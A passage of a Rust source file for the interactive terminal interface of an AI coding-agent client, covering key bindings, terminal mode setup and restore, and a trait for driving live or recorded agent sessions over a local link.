//! The interactive loop: a terminal, the keyboard, and a link to an agent.
//!
//! This module is behind the `runtime` feature because it is the only part of the crate
//! that needs a terminal and an agent. Everything the interface *shows* lives in
//! [`crate::view`] and is tested against a headless backend; what lives here is the
//! plumbing that connects it to a real keyboard and a real agent.
//!
//! ## The interface does not own the agent
//!
//! The interface is a client. It reads an agent's frames and sends it prompts over the
//! local link, and it has no idea whether the agent on the other end is a process the
//! `nanus` binary started alongside it or a service that has been running since boot.
//! That is the whole point of the split: the rich interface and the small core only have
//! to agree about one page of protocol.
//!
//! ## The event loop's shape
//!
//! Terminal applications fail in two ways that matter. The first is a panic that
//! leaves the terminal in raw mode with the alternate screen up, which is why the
//! terminal is restored in a guard rather than at the end of the function. The second
//! is blocking on a key while the agent is streaming, which is why the keyboard and
//! the link are two sources and the interface redraws on either.
//!
//! ## Keys
//!
//! The set follows [Claude Code's interactive mode][cc-keys] where this interface has
//! something to bind, so a reader arriving from there does not have to learn a second set.
//! `docs/tui.md` lists what is deliberately absent and why.
//!
//! | Key | Effect |
//! |---|---|
//! | `Enter` | submit the composer |
//! | `\` + `Enter` | insert a newline, which no terminal can misreport |
//! | `Alt+Enter` / `Shift+Enter` / `Ctrl+J` | insert a newline |
//! | `Ctrl+C` | copy what is highlighted, anywhere on the screen |
//! | `Esc` | clear the selection; then stop the running turn; then cancel the composer; then quit |
//! | `Ctrl+Q` | quit |
//! | `Ctrl+D` | quit |
//! | `Ctrl+R` | reverse-search the submitted prompts |
//! | `Ctrl+O` | switch between the one-line and full forms |
//! | `Ctrl+T` / `Ctrl+E` | summarise runs of tool calls / of reasoning |
//! | `Ctrl+K` / `Ctrl+U` / `Ctrl+Y` | delete to the line's end / the line / put it back |
//! | `Ctrl+W` / `Alt+B` / `Alt+F` | delete a word / move a word back / forward |
//! | `Alt+P` | switch to the next model the agent offers |
//! | `Alt+T` | ask for the next step of reasoning effort |
//! | `Ctrl+V` | paste an image from the clipboard, as a path |
//! | `Shift` + arrows | select text in the transcript |
//! | `Ctrl+P` | open the queue of prompts waiting for the turn to end |
//! | `Ctrl+L` | clear the transcript |
//! | `Backspace` / `Delete` | delete a character |
//! | `Up` / `Down` | move between lines, then browse submitted prompts |
//! | `PageUp` / `PageDown` | scroll the transcript |
//! | `Left` / `Right`, `Home` / `End` | move the cursor |
//! | `?` | the key list, when the prompt is empty |
//! | `@path` | name a file; `Tab` completes it |
//! | `!command` | run a shell command here, without the model |
//!
//! The mouse navigates too: the wheel scrolls the conversation, a left click in the composer
//! puts the caret where it landed, and a drag anywhere else selects the text drawn there —
//! the transcript when the pointer is over it, and the whole screen otherwise, so a dialogue
//! or the composer can be copied out as well.
//!
//! A line whose first word opens with `/` is a command the interface answers itself:
//! `/exit` and `/quit` leave, and anything else is named as unrecognised rather than sent
//! to the model. See [`crate::command`].
//!
//! [cc-keys]: https://code.claude.com/docs/en/interactive-mode

use core::future::Future;
use std::ffi::OsStr;
use std::io::{self, IsTerminal, Write as _};
use std::path::Path;
use std::time::Instant;

use crossterm::event::EventStream;
use futures::StreamExt as _;
use futures::future::LocalBoxFuture;
use nanus_adapter_config::{NanusConfig, TuiDetail, TuiTheme};
use nanus_domain::{ApprovalPolicy, Session, SessionId};
use nanus_link::Client;
use nanus_link::protocol::{
    ApprovalScope, ApprovalState, BacklogSegment, CheckpointInfo, ContextAction,
    ContextDecisionInfo, ContextEnvelope, ContextModeState, ContextStatusInfo, DecisionState,
    EffortState, Frame, FrontierInfo, GoalAction, GoalInfo, GoalState, ProviderInfo, Request,
    SessionInfo, StreamMark, TurnEnd,
};
use nanus_ports::{ReasoningEffort, StoreError, StoreHandle};
use ratatui::DefaultTerminal;
use ratatui::crossterm::event::{
    Event as TerminalEvent, KeyCode, KeyEvent, KeyEventKind, KeyModifiers, MouseButton, MouseEvent,
    MouseEventKind,
};
use tokio::sync::mpsc;

use crate::command::{Command, Submission, submission_of};
use crate::compact::Detail;
use crate::dialog::Modal;
use crate::notice::{self, Ending};
use crate::stats::{Generation, Throughput};
use crate::stream::{Admission, StreamCursor};
use crate::transcript::{Entry, Role};
use crate::view::{PendingApproval, ProviderChoice, Theme, ViewState};

/// Rows scrolled per `PageUp` or `PageDown`.
const PAGE_ROWS: i32 = 10;

/// How many files a mention query is ranked against before the view takes its window.
///
/// More than the menu shows, because the menu's window follows the selection and a reader may walk
/// down past the first screenful; bounded, because this runs on a keystroke.
const MENTION_SHOWN: u16 = 32;

/// Rows scrolled per notch of the mouse wheel.
///
/// Smaller than a page because a wheel notch is a nudge rather than a jump: a page at a
/// time with a wheel overshoots whatever the reader was aiming at.
const MOUSE_SCROLL_ROWS: i32 = 3;

/// Whether the terminal asked for no colour.
///
/// The convention is "present and not empty": an unset variable is not a request and
/// neither is one set to the empty string, so the environment cannot ask by accident.
/// Taking the value as an argument rather than reading it here is what makes the rule
/// testable — tests cannot set an environment variable, and reading it in the test module
/// would make every other test's behaviour depend on the machine it runs on.
fn no_color_requested(value: Option<&OsStr>) -> bool {
    value.is_some_and(|value| !value.is_empty())
}

/// Reads the interface's display preference from the configuration.
///
/// Here, at the boundary with the terminal, rather than inside the view, for the reason
/// [`no_color_requested`] is a function of a value rather than of the environment: the view
/// is a pure function of a transcript and a composer, and one that opened a file would
/// render differently in a test that happened to inherit a configuration from whatever
/// machine ran it.
///
/// The file is the same one the core reads, resolved the same way — the explicit path is
/// not a parameter because the interface is a separate process, given the socket and the
/// conversation and nothing else, and `NANUS_CONFIG` and the platform location reach both
/// programs equally. `nanus tui` hands on a `--config` it was given as `NANUS_CONFIG`, so that
/// path reaches both as well.
///
/// # Errors
///
/// A configuration that exists and cannot be read is an error rather than a default. It is
/// the same file the core refuses to start on, and silently drawing a transcript the reader
/// did not ask for would be the wrong kind of silence.
fn configured_preferences() -> io::Result<Preferences> {
    NanusConfig::load(None)
        .map(|config| preferences_of(&config))
        .map_err(|error| io::Error::other(format!("the configuration could not be read: {error}")))
}

/// The display preferences a configuration asks for.
///
/// A function of the configuration rather than of the file it was read from, for the reason
/// [`no_color_requested`] is a function of a value: a setting that is parsed and then dropped on
/// the way to the view is a setting that does nothing, and only a test that can hand a
/// configuration in and look at what comes out can say that each one arrives.
fn preferences_of(config: &NanusConfig) -> Preferences {
    Preferences {
        detail: detail_from(config.tui_detail),
        markdown: config.markdown,
        mermaid: config.mermaid,
        theme: configured_theme(config.tui_theme),
        mouse: config.tui_mouse,
    }
}

/// The interface's display preferences, read together from one file.
///
/// One read rather than one per setting: the file is the same file, and a load that fails
/// should be a single sentence on stderr rather than three attempts at the same thing.
struct Preferences {
    detail: Detail,
    markdown: bool,
    mermaid: bool,
    theme: Theme,
    mouse: bool,
}

/// The configured palette, before the run's `NO_COLOR` override.
fn configured_theme(preference: TuiTheme) -> Theme {
    match preference {
        TuiTheme::Terminal => Theme::default(),
        TuiTheme::Light => Theme::light(),
        TuiTheme::Dark => Theme::dark(),
        TuiTheme::HighContrast => Theme::monochrome(),
    }
}

/// Maps the configured spelling onto the rendering it selects.
///
/// Two enums rather than one because the configuration adapter cannot see the interface —
/// it sits *below* it, and the view layer must keep building without the runtime — so the
/// mapping belongs here, in the process that is both. It is an exhaustive match, so a
/// rendering the configuration grows is a build error until this decides what it means.
const fn detail_from(configured: TuiDetail) -> Detail {
    match configured {
        TuiDetail::Compact => Detail::Compact,
        TuiDetail::Full => Detail::Full,
    }
}

/// How many frames may be queued from the agent before the interface falls behind.
const FRAME_BUFFER: usize = 256;

/// Restores the terminal when it goes out of scope.
///
/// A guard rather than a call at the end of the function, because a panic between
/// entering raw mode and leaving it would otherwise leave the user's terminal unusable
/// — the failure that makes a TUI feel broken even after it is fixed.
struct TerminalGuard {
    terminal: DefaultTerminal,
    /// Whether the keyboard protocol was asked for, so it is only given back if it was.
    enhanced: bool,
    /// Whether the mouse was captured, so it is only released if it was.
    mouse: bool,
    /// Whether the cursor's shape was asked for, so it is only given back if it was.
    cursor: bool,
    /// Whether pastes were asked for in brackets, so the mode is only given back if it was.
    paste: bool,
}

impl TerminalGuard {
    /// Enters raw mode, the alternate screen, mouse reporting, and — where the terminal
    /// supports it — the keyboard protocol that reports modifiers.
    ///
    /// A terminal in its default mode sends one byte for `Enter`, and it is the same byte
    /// whether or not Shift is held: `Shift+Enter` is not a key a program is told about,
    /// it is a key that arrives as `Enter`. Terminals that implement the kitty keyboard
    /// protocol can say otherwise, so the protocol is requested when the terminal
    /// answers that it speaks it, and not requested when it does not — a terminal that
    /// does not understand the request may print the escape sequence instead.
    ///
    /// Mouse reporting is optional: `tui_mouse = false` preserves the terminal's selection.
    /// A terminal that does not speak it ignores the request, and the keyboard remains sufficient.
    ///
    /// Pastes are asked for in brackets — see [`enable_bracketed_paste`] — so that pasted text
    /// arrives as text rather than as the keys that would have typed it.
    fn enter(capture_mouse: bool) -> Self {
        let terminal = ratatui::init();
        let mouse = mouse_captured(capture_mouse, enable_mouse);
        let enhanced = enable_keyboard_protocol();
        let cursor = enable_bar_cursor();
        let paste = enable_bracketed_paste();
        Self {
            terminal,
            enhanced,
            mouse,
            cursor,
            paste,
        }
    }

    /// Returns the terminal to draw into.
    fn terminal(&mut self) -> &mut DefaultTerminal {
        &mut self.terminal
    }
}

impl Drop for TerminalGuard {
    fn drop(&mut self) {
        // Given back first, and on every way out — a clean exit, an error, a panic that
        // unwinds through here — so the shell that inherits the terminal is not handed pastes
        // wrapped in brackets it did not ask for and may print.
        if self.paste {
            let _ = crossterm::execute!(io::stdout(), crossterm::event::DisableBracketedPaste);
        }
        // Given back before the screen is restored, so the shell that inherits the
        // terminal is not left with a mouse mode it never asked for.
        if self.mouse {
            let _ = crossterm::execute!(io::stdout(), crossterm::event::DisableMouseCapture);
        }
        if self.cursor {
            // The shape the reader configured, not a guess at it: the terminal knows its default.
            let shape = crossterm::cursor::SetCursorStyle::DefaultUserShape;
            let _ = crossterm::execute!(io::stdout(), shape);
        }
        if self.enhanced {
            // Given back before the screen is restored, so the shell that inherits the
            // terminal does not inherit a keyboard mode it never asked for.
            use crossterm::event::PopKeyboardEnhancementFlags;
            let _ = crossterm::execute!(io::stdout(), PopKeyboardEnhancementFlags);
        }
        ratatui::restore();
    }
}

/// Asks the terminal to draw its cursor as a steady bar while the interface is up.
///
/// The caret is a reversed cell, and the real cursor sits on that same cell so that a screen
/// magnifier or an input method knows where typing happens. A block cursor is the trouble with
/// that: a terminal that takes the cursor's colours from the cell it is over — Alacritty by
/// default, kitty and Ghostty when configured to — draws a block by reversing the cell, and
/// reversing a reversed cell draws ordinary text, so the caret vanishes exactly where it is. A bar
/// marks the insertion point without covering the cell, whatever the terminal does with colour.
/// Steady rather than blinking, because nothing here should flash that the reader did not ask to.
///
/// Returns whether the request was made. A terminal that does not know the sequence ignores it and
/// keeps the shape it had, which leaves the interface exactly as it was before this was asked.
fn enable_bar_cursor() -> bool {
    match crossterm::execute!(io::stdout(), crossterm::cursor::SetCursorStyle::SteadyBar) {
        Ok(()) => true,
        Err(error) => {
            tracing::debug!(%error, "the cursor shape could not be set");
            false
        }
    }
}

/// Asks the terminal to deliver a paste whole, between brackets, rather than as keystrokes.
///
/// A terminal that is not asked types a paste: every character arrives as the key that would
/// have produced it, and a line break arrives as `Enter`. In a composer where `Enter` sends,
/// that made a pasted paragraph a prompt per line — and a pasted line beginning with `!` a
/// shell command, run the moment its line break arrived, by someone who had only meant to
/// paste. Asked, the terminal sends the text as one event, and the interface puts it in the
/// composer as text for the reader to send or not ([`handle_paste`]).
///
/// Returns whether the request was made. A terminal that does not know the mode ignores it and
/// goes on typing its pastes, which is where the interface was before; nothing here can tell
/// which kind of terminal it is talking to.
fn enable_bracketed_paste() -> bool {
    match crossterm::execute!(io::stdout(), crossterm::event::EnableBracketedPaste) {
        Ok(()) => true,
        Err(error) => {
            tracing::debug!(%error, "bracketed paste could not be enabled");
            false
        }
    }
}

/// Captures the mouse only when the reader has not kept it for the terminal.
///
/// Returns whether it was captured, which is what decides whether it is released on the way out.
/// The request is passed in rather than made here so that the one thing `tui_mouse = false`
/// promises — that the terminal is never asked, and its own selection keeps working — is a
/// statement a test can make without a terminal to ask.
fn mouse_captured(wanted: bool, request: impl FnOnce() -> bool) -> bool {
    wanted && request()
}

/// Asks the terminal to report mouse events.
///
/// Returns whether the request was made. A write that fails leaves the interface exactly
/// as it was before the feature existed — keyboard-only — which is why this is a
/// best-effort upgrade rather than a requirement, like [`enable_keyboard_protocol`].
fn enable_mouse() -> bool {
    match crossterm::execute!(io::stdout(), crossterm::event::EnableMouseCapture) {
        Ok(()) => true,
        Err(error) => {
            tracing::debug!(%error, "mouse capture could not be enabled");
            false
        }
    }
}

/// Asks the terminal to report key modifiers, if it can.
///
/// Returns whether the request was made. Anything that goes wrong — a terminal that does
/// not answer, a write that fails — leaves the interface exactly as it was before the
/// feature existed, which is why this is a best-effort upgrade rather than a requirement.
fn enable_keyboard_protocol() -> bool {
    use crossterm::event::{KeyboardEnhancementFlags, PushKeyboardEnhancementFlags};

    match crossterm::terminal::supports_keyboard_enhancement() {
        Ok(true) => {
            // `DISAMBIGUATE_ESCAPE_CODES` is the flag that makes `Shift+Enter` its own
            // key rather than another `Enter`. The others are deliberately not asked for:
            // reporting key *release* would double every keystroke, and reporting
            // alternate keys would make `Ctrl+T` arrive as something else on keyboards
            // with dead keys.
            let flags = KeyboardEnhancementFlags::DISAMBIGUATE_ESCAPE_CODES;
            match crossterm::execute!(io::stdout(), PushKeyboardEnhancementFlags(flags)) {
                Ok(()) => true,
                Err(error) => {
                    tracing::debug!(%error, "the keyboard protocol could not be enabled");
                    false
                }
            }
        }
        Ok(false) => {
            tracing::debug!("this terminal does not report key modifiers");
            false
        }
        Err(error) => {
            tracing::debug!(%error, "the keyboard protocol could not be queried");
            false
        }
    }
}

/// Where the interface gets its conversation from.
///
/// Two implementations, and the difference is the whole reason this trait exists: an
/// agent can *run* a turn, and a recorded session cannot. Keeping that apart means
/// browsing a transcript neither needs an agent nor pretends to be able to talk to one.
pub trait SessionSource {
    /// The session to display.
    fn session(&self) -> &Session;

    /// What to call the session in the title bar, when it has a name worth showing.
    ///
    /// `None` is the ordinary case for a recording, which announces itself with a banner
    /// instead, and for a live conversation the agent did not name.
    fn label(&self) -> Option<&str> {
        None
    }

    /// The name the session holds, when it holds one.
    ///
    /// Unlike [`SessionSource::label`], never a fallback such as a short id: a warning that says a
    /// session is "named" something must be quoting a name a reader can resume it by.
    fn name(&self) -> Option<&str> {
        None
    }

    /// Rows to scroll back from the end when the interface opens.
    ///
    /// A conversation opens at its end, which is where the answer is; a reader who wants
    /// to show or review the *middle* of one — the reasoning and the tool calls — needs a
    /// way to start there rather than scrolling by hand.
    fn initial_scroll(&self) -> u32 {
        0
    }

    /// Whether a prompt can be sent.
    ///
    /// `false` means the interface is reading rather than driving: a submission is
    /// refused with an explanation instead of being silently dropped.
    fn accepts_prompts(&self) -> bool {
        false
    }

    /// The approval state to draw before the agent says anything, if one was asked for.
    ///
    /// `None` leaves the default in place, which is what the interface does when it was
    /// told nothing. A live conversation is corrected by the agent's own
    /// [`Frame::ApprovalChanged`] as soon as it attaches, so this only has to be right for
    /// the moment before that frame arrives — and for a recording, which has no agent.
    fn initial_approval(&self) -> Option<ApprovalPolicy> {
        None
    }

    /// The directory a pasted file has to be written inside to be readable by the tools.
    ///
    /// The tools are rooted at the workspace, so a paste written anywhere else is one the model
    /// cannot read. `None` is a source with nowhere to put one.
    fn workspace(&self) -> Option<&str> {
        None
    }

    /// The models this source may be switched between, in the agent's own order.
    ///
    /// Empty when there is nothing to switch: a recorded transcript has no agent, so the key
    /// says so rather than offering a list that nothing would honour.
    fn models(&self) -> &[String] {
        &[]
    }

    /// Whether the active provider accepts free-form `/model <id>` values beyond [`Self::models`].
    fn allow_custom_models(&self) -> bool {
        false
    }

    /// Number of leading entries in [`Self::models`] that come from configuration rather than
    /// dynamic `/model <id>` switches, when reported by the agent handshake.
    fn configured_models(&self) -> Option<usize> {
        None
    }

    /// The effort steps each offered model takes, by model id, from the agent's handshake.
    ///
    /// Empty for a source with no agent, so the chooser offers the whole neutral scale no more
    /// than it offers a model the agent would not accept.
    fn model_efforts(&self) -> Vec<(String, Vec<String>)> {
        Vec::new()
    }

    /// The provider the conversation is being answered by, when one was said.
    fn provider(&self) -> Option<&str> {
        None
    }

    /// The plan in force for that provider, when one was said.
    fn plan(&self) -> Option<&str> {
        None
    }

    /// The provider-and-plan choices the agent offered, from its handshake.
    ///
    /// Empty for a source with no agent, so the chooser is never drawn for a recording.
    fn providers(&self) -> Vec<ProviderChoice> {
        Vec::new()
    }

    /// Which model the conversation is being answered by, when one was said.
    ///
    /// `None` means nothing recorded one — a session from before the configuration was written
    /// down — which the title bar draws as nothing rather than as a guess.
    fn model(&self) -> Option<&str> {
        None
    }

    /// The reasoning effort the conversation is being answered at, when one is known.
    ///
    /// `None` means nothing said — an adapter without a notion of effort, or a recording made
    /// before effort was recorded — and the title bar draws nothing rather than a guess.
    fn effort(&self) -> Option<ReasoningEffort> {
        None
    }

    /// Whether a turn is already running when the interface opens.
    ///
    /// A client that attaches mid-turn has missed the prompt that started it, so nothing
    /// else tells it the session is busy: without this, its first prompt would be sent to
    /// an agent that cannot take it and refused, rather than queued behind the turn in
    /// flight. The default is `false`, which is every source that cannot run a turn.
    fn initial_busy(&self) -> bool {
        false
    }

    /// Starts whatever background work the source needs, inside the interface's task set.
    ///
    /// Called once, after the event loop's own channel exists and before the first frame
    /// is drawn. A source with nothing to start does nothing, which is why this has a
    /// default. It takes `&mut self` because starting the work means *handing over* the
    /// connection: the transport belongs to a task from here on, not to the source.
    fn attach(&mut self, _frames: &mpsc::Sender<Frame>) {}

    /// Sends one prompt. Progress arrives on the channel [`SessionSource::attach`] was
    /// given.
    fn submit(&mut self, _prompt: String) {}

    /// Asks the agent to stop the turn running in this session.
    ///
    /// A default of doing nothing: a source that cannot run a turn — a recording — has
    /// nothing to stop, and the interface never asks one to.
    fn interrupt(&mut self) {}

    /// Answers the agent's approval question about one call.
    ///
    /// `always` is a standing permission for the session rather than for this call alone. A
    /// default of doing nothing, for the same reason as [`SessionSource::interrupt`]: a
    /// recording is never asked anything.
    fn answer(&mut self, _call_id: &str, _allow: bool, _always: bool) {}

    /// Tells the agent which approval state to use from now on.
    ///
    /// A default of doing nothing, for the same reason as [`SessionSource::interrupt`]: a
    /// recording has no agent to tell, and its displayed state is whatever the flag said.
    fn set_approval(&mut self, _policy: ApprovalPolicy) {}

    /// Tells the agent which model to use from now on.
    ///
    /// A default of doing nothing, for the same reason as [`SessionSource::set_approval`]: a
    /// recording has no agent to tell, and the model it shows is the one it was recorded with.
    fn set_model(&mut self, _model: &str) {}

    /// Tells the agent how much reasoning effort to ask for from now on.
    ///
    /// A default of doing nothing, for the same reason as [`SessionSource::set_model`]: a
    /// recording has no agent to tell.
    fn set_effort(&mut self, _effort: ReasoningEffort) {}

    /// Tells the agent which provider and plan to send requests to from now on.
    ///
    /// A default of doing nothing, for the same reason as [`SessionSource::set_model`]: a recording
    /// has no agent to tell, and the provider it shows is the one it was recorded with.
    fn set_provider(&mut self, _provider: &str, _plan: Option<&str>) {}

    /// Tells the agent to file a credential for a provider's plan.
    ///
    /// A default of doing nothing, for the same reason as [`SessionSource::set_provider`].
    fn set_credential(&mut self, _provider: &str, _plan: Option<&str>, _key: &str) {}

    /// Tells the agent to change or report the session's goal.
    ///
    /// A default of doing nothing, for the same reason as [`SessionSource::set_approval`]: a
    /// recording has no agent to tell, and the interface refuses `/goal` on one rather than
    /// sending a request nowhere.
    fn set_goal(&mut self, _action: GoalAction) {}

    /// Asks the agent to report, switch or reset the session's context.
    ///
    /// A default of doing nothing, for the same reason as [`SessionSource::set_goal`]: a recording
    /// has no agent, and the interface refuses `/context` on one rather than sending it nowhere.
    fn set_context(&mut self, _action: ContextAction) {}

    /// Follows an attachment the agent made on this connection, after a `New` or a committed
    /// handoff.
    ///
    /// The session the source reports is the one the connection is in now, so an exit summary reads
    /// the conversation the reader was last in rather than the one that was opened. A default of
    /// doing nothing: a recording is never moved.
    fn attached_to(&mut self, _session: &SessionInfo) {}

    /// Starts a new conversation, leaving the one attached to the agent's own record of it.
    ///
    /// A default of doing nothing: a recording has no agent to start one in, and `/clear` asks for
    /// it only on a live session.
    fn new_session(&mut self) {}

    /// Asks the agent to draft a handoff from the attached managed session, into a session named
    /// `name`.
    fn handoff_draft(&mut self, _name: Option<String>) {}

    /// Asks the agent to commit the handoff draft it made under `draft_id`.
    fn handoff_commit(&mut self, _draft_id: &str) {}

    /// Asks the agent to draft a compaction of the attached legacy session.
    fn compact_draft(&mut self) {}

    /// Asks the agent to commit the compaction draft it made under `draft_id`.
    fn compact_commit(&mut self, _draft_id: &str) {}

    /// Where the session's stream stood when this source attached to it.
    ///
    /// `None` for a source with no stream — a recording — whose view then accepts no context
    /// frame as its own.
    fn stream(&self) -> Option<StreamCursor> {
        None
    }

    /// A sentence the transcript opens with, when reading the stored session went wrong.
    ///
    /// A store that could not be read, or a stored file that is not the prefix the agent named, is
    /// said out loud rather than shown as an empty conversation.
    fn opening_notice(&self) -> Option<String> {
        None
    }

    /// Re-reads the session from wherever it is authoritative, before the summary is drawn.
    ///
    /// A live session's copy here is a snapshot taken when this interface attached, and the
    /// agent writes what happens to the store as turns end — so by the time the reader leaves,
    /// the store can hold turns this copy has never seen. The summary printed on the way out
    /// claims to be the session's, so it is taken from the store rather than from the snapshot.
    ///
    /// A source with nothing behind it — a recording — does nothing, and a source whose
    /// session cannot be re-read keeps the copy it has rather than failing the exit.
    fn refresh(&mut self) {}

    /// Releases whatever the source owns.
    ///
    /// # Errors
    ///
    /// Returns a message when teardown fails. The interface has already been restored by
    /// the time this runs, so a failure is reported rather than fatal.
    fn shutdown(&self) -> Result<(), String> {
        Ok(())
    }
}

/// Opens a recorded session for reading.
///
/// With no id, the most recent session is opened, which is what `nanus tui --session`
/// means.
///
/// # Errors
///
/// Returns a message when the store cannot be read or the session does not exist. An id
/// that does not exist is only reported as missing — `nanus sessions` is what lists the
/// ones that do, so a mistyped uuid is worth checking against it.
pub fn view(
    store: &StoreHandle,
    id: Option<&str>,
    scroll_back: u32,
    approval: Option<ApprovalPolicy>,
) -> Result<(), String> {
    let store = std::rc::Rc::clone(store);
    let requested = id.map(str::to_owned);
    let session = block_on(async move {
        let chosen = match requested {
            Some(raw) => Some(SessionId::new(raw)),
            None => store
                .list()
                .await
                .map_err(|error| error.to_string())?
                .into_iter()
                .max_by_key(|summary| summary.last_event_at_ms)
                .map(|summary| summary.id),
        };
        let Some(id) = chosen else {
            return Err(String::from("no sessions recorded; run a task first"));
        };
        store.load(&id).await.map_err(|error| error.to_string())
    })?;
    let mut recording = Recording::new(session)
        .scrolled_back(scroll_back)
        .approving(approval);
    run_source(&mut recording).map_err(|error| error.to_string())
}

/// Drives a future to completion on the kernel runtime.
///
/// The setup path is synchronous and the process has already entered the runtime, so this
/// is `block_on` on the same thread rather than a second runtime.
fn block_on<F: Future>(future: F) -> F::Output {
    nanus_kernel::runtime::block_on(future)
}

/// A recorded session, opened for reading.
pub struct Recording {
    session: Session,
    /// Rows to scroll back from the end when the interface opens.
    scroll_back: u32,
    /// The approval state to draw, from a startup flag.
    approval: Option<ApprovalPolicy>,
}

impl Recording {
    /// Wraps a recorded session, opening at its end.
    #[must_use]
    pub const fn new(session: Session) -> Self {
        Self {
            session,
            scroll_back: 0,
            approval: None,
        }
    }

    /// Opens `rows` back from the end, for reviewing the middle of a conversation.
    #[must_use]
    pub const fn scrolled_back(mut self, rows: u32) -> Self {
        self.scroll_back = rows;
        self
    }

    /// Draws this approval state before anything else is known.
    #[must_use]
    pub const fn approving(mut self, approval: Option<ApprovalPolicy>) -> Self {
        self.approval = approval;
        self
    }
}

impl SessionSource for Recording {
    fn session(&self) -> &Session {
        &self.session
    }

    /// Where the recorded session ran, which is where a paste would go: a recording has no agent
    /// to ask, but it does know its own working directory.
    fn workspace(&self) -> Option<&str> {
        Some(self.session.cwd())
    }

    /// The model the session was recorded under, which is what a reader of it wants to know
    /// and is not a claim about anything that could be switched.
    fn model(&self) -> Option<&str> {
        self.session
            .origin()
            .and_then(|origin| origin.model.as_deref())
    }

    fn initial_scroll(&self) -> u32 {
        self.scroll_back
    }

    fn initial_approval(&self) -> Option<ApprovalPolicy> {
        self.approval
    }
}

/// What the interface was asked to talk to.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Target {
    /// A new session, recorded under `name` if one was given.
    New {
        /// The name to record it under, if any.
        name: Option<String>,
    },
    /// A session that already exists, named by a name or an id.
    Resume(String),
}

/// A live conversation, held by an agent on the other end of the link.
///
/// The interface does not own the session — the agent does, and this is one view of it.
/// That is what makes a resume possible: the conversation is loaded from the store as it
/// is already written down, the connection is attached to it, and everything after that
/// arrives as frames.
pub struct Remote {
    session: Session,
    label: String,
    /// The name the agent says the session holds, when it holds one.
    name: Option<String>,
    /// The store the conversation is written to by the agent, kept so the session can be
    /// re-read when the interface leaves.
    ///
    /// The copy above is a snapshot taken when this client attached: the agent owns the
    /// conversation, so everything that happened while the interface was open is in the
    /// store and not necessarily in the copy.
    store: StoreHandle,
    client: Option<Client>,
    requests: mpsc::UnboundedSender<Request>,
    pending: Option<mpsc::UnboundedReceiver<Request>>,
    /// The approval state a startup flag asked for, sent once the agent is attached.
    approval: Option<ApprovalPolicy>,
    /// The workspace the agent's tools are confined to, which is where a paste has to go.
    workspace: String,
    /// The model the agent reported, and the ones it offers to switch between.
    model: Option<String>,
    models: Vec<String>,
    /// Whether the active provider accepts arbitrary validated model ids via `/model <id>`.
    allow_custom_models: bool,
    /// Number of leading entries in `models` from configuration, when reported by the agent.
    configured_models: Option<usize>,
    /// The effort steps each offered model takes, by model id, from the handshake.
    model_efforts: Vec<(String, Vec<String>)>,
    /// The provider the agent reported, the plan in force, and the choices it offered.
    provider: Option<String>,
    plan: Option<String>,
    providers: Vec<ProviderChoice>,
    /// The reasoning effort the agent reported, when it has one.
    effort: Option<ReasoningEffort>,
    /// Whether a turn was already running in the session when it was attached to.
    busy: bool,
    /// Where the session's stream stood at the attachment barrier.
    ///
    /// The log was read through this frontier and no further: the agent snapshots the running
    /// turn when it answers the attachment and this client reads the store afterwards, so a file
    /// that has grown in between holds part of what the backlog and the live frames are about to
    /// deliver. Reading only the advertised prefix is what makes the two add up to the
    /// conversation exactly once; see [`read_through`].
    stream: StreamMark,
    /// What reading the store through that frontier went wrong with, if anything did.
    notice: Option<String>,
}

impl Remote {
    /// Connects to the agent listening at `path` and attaches to `target`.
    ///
    /// # Errors
    ///
    /// Returns a message when nothing is listening, the agent refuses the session, or the
    /// store cannot be read. The message is already user-facing, so it is not wrapped
    /// again.
    pub async fn connect(
        path: &Path,
        store: &StoreHandle,
        target: Target,
        approval: Option<ApprovalPolicy>,
    ) -> Result<Self, String> {
        let mut client = Client::connect(path)
            .await
            .map_err(|error| error.to_string())?;
        let agent = client.info().clone();
        let attachment = match target {
            Target::New { name } => client.start_at(name).await,
            Target::Resume(reference) => client.attach_at(&reference).await,
        }
        .map_err(|error| error.to_string())?;
        let (attached, stream) = (attachment.session, attachment.stream);
        // A state named at startup is sent to the agent before the interface draws, so a
        // reader who asked for `all_calls` is not asked about the first call while the
        // request is still in flight. The agent answers with its own state either way.
        if let Some(policy) = approval {
            client
                .set_approval(wire_state(policy))
                .await
                .map_err(|error| error.to_string())?;
        }
        let workspace = agent.workspace.clone();
        let (session, notice) = history(store, &attached, &stream.frontier, &agent.workspace).await;
        let name = attached.name.clone();
        let label = attached.name.unwrap_or_else(|| short_id(&attached.session));
        let busy = attached.busy;
        let (requests, pending) = mpsc::unbounded_channel();
        Ok(Self {
            session,
            workspace,
            label,
            name,
            store: std::rc::Rc::clone(store),
            client: Some(client),
            requests,
            pending: Some(pending),
            approval,
            model: Some(agent.model.clone()),
            models: agent.models.clone(),
            allow_custom_models: agent.allow_custom_models,
            configured_models: agent.configured_models,
            model_efforts: agent
                .model_efforts
                .iter()
                .map(|entry| {
                    (
                        entry.model.clone(),
                        entry
                            .efforts
                            .iter()
                            .map(|state| view_effort(*state).as_str().to_owned())
                            .collect(),
                    )
                })
                .collect(),
            effort: agent.effort.map(view_effort),
            provider: (!agent.provider.is_empty()).then(|| agent.provider.clone()),
            plan: (!agent.plan.is_empty()).then(|| agent.plan.clone()),
            providers: provider_choices(&agent.providers),
            busy,
            stream,
            notice,
        })
    }
}

/// The first few characters of a session id, for a title bar.
///
/// A uuid is too long to draw and too wide to read, and eight characters is what the
/// session listing shows and what a person copies.
fn short_id(id: &str) -> String {
    id.chars().take(8).collect()
}

/// Reads the conversation a client has attached to, through the frontier it was told.
///
/// The history comes from the store rather than down the link, and only as far as the
/// attachment's frontier: everything past it reaches this client as the backlog and the live
/// frames, so reading further would draw it twice. See [`read_through`] for what is checked.
async fn history(
    store: &StoreHandle,
    attached: &SessionInfo,
    frontier: &FrontierInfo,
    workspace: &str,
) -> (Session, Option<String>) {
    let id = SessionId::new(&attached.session);
    let loaded = store.load(&id).await;
    read_through(loaded, &id, frontier, workspace)
}

/// Keeps exactly the prefix of a stored session that an attachment's frontier names.
///
/// What can come back, and what each is:
///
/// - **Nothing is stored, and the frontier is empty.** A brand-new session, which is not a
///   failure at all: it is a conversation that has not said anything yet.
/// - **A file at least as long as the frontier, whose prefix has the advertised digest.** The
///   ordinary case. A longer file is clipped to the frontier: the agent checkpointed after it
///   answered the attachment, and what it wrote is already on its way down the link.
/// - **Anything else** — a file shorter than the frontier, one whose prefix is not the one the
///   agent is holding, nothing stored where the agent says something is, or a log that cannot be
///   read. The client can still talk, so it is given an empty conversation rather than refused,
